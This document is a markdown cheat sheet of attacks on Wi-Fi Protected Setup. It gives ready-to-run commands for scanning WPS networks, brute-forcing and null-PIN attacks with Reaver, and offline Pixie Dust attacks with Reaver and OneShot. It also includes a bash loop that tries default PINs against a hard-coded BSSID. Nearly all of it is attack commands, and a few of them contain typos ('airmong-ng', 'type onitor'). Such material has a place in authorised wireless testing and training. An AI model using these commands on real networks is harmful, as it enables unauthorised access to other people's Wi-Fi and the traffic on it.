# WPS Attacks

**WPS Modes**

| Acronym | Description |
|---------|-------------|
| DISP | The Access Point generates a PIN in its administrative setup portal, and the PIN can be found there. |
| ETHER | A rare mode that allows enrollees and registrars to undergo setup over Ethernet. |
| EXTNFC | WPS using Near Field Communication. |
| INTNFC | WPS using Near Field Communication. |
| KPAD | Keypad PIN method configuration. Enrollees connect by entering the WPS PIN into a keypad on the client device. |
| LAB | The PIN is displayed on a label attached to the access point itself. |
| Locked | WPS is locked. This can occur from too many incorrect guesses. |
| NFCINTF | WPS using Near Field Communication. |
| PBC | Push Button Configuration. Allows clients to join by pressing the WPS button on both the access point and the client device. |
| USB | Data is transferred between the access point and the client through a USB interface. |

Enable monitor mode

```
sudo airmong-ng start wlan0
```
```
iwconfig
```

## Reconnaissance

### 1) Scan WPS networks

Multiple targets

```
sudo airodump-ng --wps --ignore-negative-one wlan0mon
```

Single target

```
sudo airodump-ng --wps --ignore-negative-one -c NUM --bssid BSSID wlan0mon
```

**OR**

```
sudo wash -i wlan0mon
```
Verbose output

```
sudo wash -j -i wlan0mon
```

### 2) Check which vendor is associated with the access point

```
sudo grep -i "FIRST_6_CHARS_OF_OUR_MAC_ADDRESS"  /var/lib/ieee-data/oui.txt
```

# Online Attacks

## Attacking with Reaver tool

### 1) Enable monitor mode

Not with aimon-ng due to a known bug that causes Reaver to malfunction.

```
sudo iw dev wlan0 interface add mon0 type monitor
```
```
ifconfig mon0 up
```
```
iwconfig
```

### 2) Enumerate WPS enabled WiFi networks

```
sudo airodump-ng mon0 --wps
```

### 3) Attack with Reaver

Brute force attack

```
sudo reaver -i mon0 -b BSSID -c NUM
```

Brute force attack with a knwkn half PIN

```
sudo reaver -i mon0 -b BSSID -c NUM -p 1234
```

Null PIN attack

```
sudo reaver -b BSSID -c NUM -i mon0 -p ""
```

WPA-PSK retrieval with a known PIN

```
sudo reaver -i mon0 -b BSSID -p PIN
```

## Pre-Defined PINs

Tool: https://github.com/drygdryg/wpspin

### 1) Generate any and all possible PINs associated with target BSSID

```
sudo wpspin -A BSSID
```

Extract only the PINs from the tool

```
wpspin -A BSSID | grep -Eo '\b[0-9]{8}\b' | tr '\n' ' '
```

### 2) Automate the process with Bash

```
#!/bin/bash

#We add generated PINs into this list
PINS='73834410 94229882 73834410 06490959 11184812 63311501 11184812 36499373 63313604 99956042 95661469 89478486 11184812 11184812 95755212 20854836 20144326 33946153 13142452 74163052 51875350 43977680 56587340 95719115 48563710 92148659 05294176 89532331 68175542 71412252 80652847 76229909 46264848 82799427 20233921 31957199 10864111 62327145 30432031 90970948 22369628 33554433 34259283 35611530 20172527 67958146 12345670 74244973'

for PIN in $PINS
do
    echo Attempting PIN: $PIN
    sudo reaver --max-attempts=1 -l 100 -r 3:45 -i mon0 -b 60:38:E0:A2:3D:2A -c 1 -p $PIN
done
echo "PIN Guesses Complete"
```

### 3) Run script to attack

```
sudo bash guess.sh
```

**BONUS: Vendor lookup example**

```
grep -i "60-38-E0" /var/lib/ieee-data/oui.txt
```

# Offline Attacks

## Pixie Dust

### 1) Enable monitor mode

```
sudo iw dev wlan0 interface add mon0 type onitor
```
```
ifconfig mon0 up
```
```
iwconfig
```

### 2) Scan for available WiFi networks

```
sudo airodump-ng mon0 --wps
```

### 3) Launch Pixie Dust attack

**Reaver**

Retrieve PIN

```
sudo reaver -K 1 -vvv -b BSSID -c NUM -i mon0
```

Retrieve PSK

```
sudo reaver -b BSSID -c NUM -p PIN -i mon0
```

**Oneshot**

Tool: https://github.com/fulvius31/OneShot/tree/master

Run the attack

```
sudo python3 /home/user/OneShot/oneshot.py -b BSSID -i mon0 -K
```

# Push Button Configuration (PBC)

### 1) Enumerate networks in PBC mode

```
sudo airodump-ng wlan0mon -c NUM --wps
```

### 2) Scan for available access points to obtain their BSSID

```
sudo iwlist wlan0 scan | grep 'Cell\|Quality\|ESSID\|IEEE'
```

**OR**

```
sudo wpa_cli scan_results
```

### 3) Upon identifying our target, PUSH THE WPS BUTTON and run the following command

```
sudo wpa_cli wps_pbc BSSID
```

### 4) After a few seconds, verify that we are connected

```
sudo systemctl status wpa_supplicant
```

### 5) Obtain a valid IP address within the access point's subnet

```
sudo dhclient wlan0
```
```
ifconfig
```

**Alternative: Oneshot**

Now do similar steps, but use Oneshot instead (PRESS THE WPS BUTTON TO WORK):

```
sudo python3 /home/user/OneShot/oneshot.py -i wlan0mon --pbc
